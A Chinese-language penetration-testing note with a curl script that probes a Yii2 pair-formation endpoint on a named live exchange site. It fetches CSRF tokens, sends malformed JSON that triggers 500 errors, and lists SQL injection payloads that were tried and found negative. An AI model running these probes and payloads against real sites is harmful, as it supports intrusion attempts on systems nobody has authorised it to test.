# giveId 传 JSON 对象：按键名 ['id'] 取值后强转 int，缺 id 键即未捕获异常 500

## 适用面
Yii2 / PHP 站点里「前端把整个 JSON 塞进一个表单字段（本例 `data=`）」的接口。
这类接口常把 `data.giveId` 当标量处理：若传对象，PHP 数组键取不到 → 未捕获异常 → 500。
真正要拿到的不是 500 本身（低危），而是**机制还原**：`{"id":6}` ≡ `6`，说明取值路径是
`$data['giveId']['id']` 再 `(int)` 强转。机制清楚后，才能判断是否存在条件数组下推（本例排除）。

## 前置
- 无需账号（匿名）
- 先 GET 一个换汇页拿 CSRF：`<meta name="csrf-token" content="...">`，同响应 `Set-Cookie` 里的
  `advanced-site` / `language` / `_csrf-site` 要一起带上（`-c/-b` 配对）
- 请求头：`X-Requested-With: XMLHttpRequest` + `Accept: application/json` +
  `Content-Type: application/x-www-form-urlencoded`
- 直连源站（Host/SNI 一致）；经 Cloudflare 亦可

## 步骤
```bash
H='https://24xbtc.net'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
# 1) 取 CSRF 与会话
curl -sS -k --noproxy '*' -A "$UA" -c ck.txt "$H/obmen_BTC_to_USDC" -o page.html
TOKEN=$(grep -oE '<meta name="csrf-token" content="[^"]+"' page.html | head -1 | sed 's/.*content="//;s/"$//')

# 2) 二次封装：所有请求共用
pf(){ curl -sS -k --noproxy '*' -A "$UA" -b ck.txt -c ck.txt \
  -H 'X-Requested-With: XMLHttpRequest' -H 'Accept: application/json' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -o /tmp/r.bin -w '%{http_code} %{size_download} %{time_total}\n' \
  -X POST "$H/exchanger/steps/pair-formation?new=1" \
  --data-urlencode "_csrf-site=$TOKEN" --data-urlencode "data=$1"; }

# 3) 基线（注意：正常耗时本就 23~27s，判延时前必须记这个基线）
pf '{"giveId":6,"receiveId":59}'          # 200 / 9521~9532B / 36 键 JSON

# 4) 漏洞本体：giveId 传对象且无 id 键 → 500 / 27313B / 约 0.9s
pf '{"giveId":{"a":1},"receiveId":59}'
pf '{"giveId":{"x":0},"receiveId":59}'
pf '{"giveId":{"id":99999},"receiveId":59}'   # id 值为不存在 → 仍 500
pf '{"giveId":{"id":{"in":[6]}},"receiveId":59}'  # 条件数组形态 → 仍 500（不下推）

# 5) 机制还原：带合法 id 键即等价于标量
pf '{"giveId":{"id":6},"receiveId":59}'    # 200，与 giveId=6 同构（rate(59) 一致）
pf '{"giveId":{"id":"59abc"},"receiveId":59}'  # 200，等价 giveId=59（字符串被强转）
pf '{"giveId":{"id":6,"zz":1},"receiveId":59}' # 未知键被忽略，仍是 6

# 6) 对称面负向：receiveId 侧无同类异常
pf '{"giveId":6,"receiveId":{"a":1}}'      # 200 正常报价
```

## 判据
- `500 / 27313B / Yii2 通用错误页（<title></title> 为空）` ⇒ 未捕获异常命中
- `200 / 36 键 JSON` 且 `rate(59)` 与标量同构 ⇒ `{"id":N}` 被正确解析为 N
- 500 页正文 grep `SQLSTATE|PDOException|Stack trace|vendor/yiisoft|Unknown column|mysql`
  全部 0 命中 ⇒ **不泄露任何信息**，本条只是低危健壮性缺口

## 同批证伪（重要，避免重复劳动）
- 接口正常耗时本身就 23–27s（报价计算），**SLEEP(3) 无叠加延时可判**：
  `giveId="6 AND SLEEP(3)"` → 200 / 9530B / 25.2s，落在正常波动区间
- 字符串型注入载荷全部退化为 int 6：`6 AND 1=1` 与 `6 AND 1=2` 响应逐字相同，
  `6'`、`6"` 同样 → 无布尔/时间分叉，**SQL 注入阴性**
- 条件数组（`{"id":{"in":[6]}}`、`{"or":["id=6"]}`）不会下推为 SQL 条件，只触发同一个 500
- 同批 40+ 载荷已覆盖，本条不应再按 SQLi 方向重测

## 失败时的常见原因
- 缺 `_csrf-site` 或 Cookie 不配对 → 400/302，看不到判据
- 不带 `X-Requested-With: XMLHttpRequest` → 可能走 HTML 分支，响应形态完全不同
- 请求体不用 `--data-urlencode` 手拼 → `data=` 里的 JSON 被截断
- 经代理/改写层 → 响应体被改，500/200 判定失真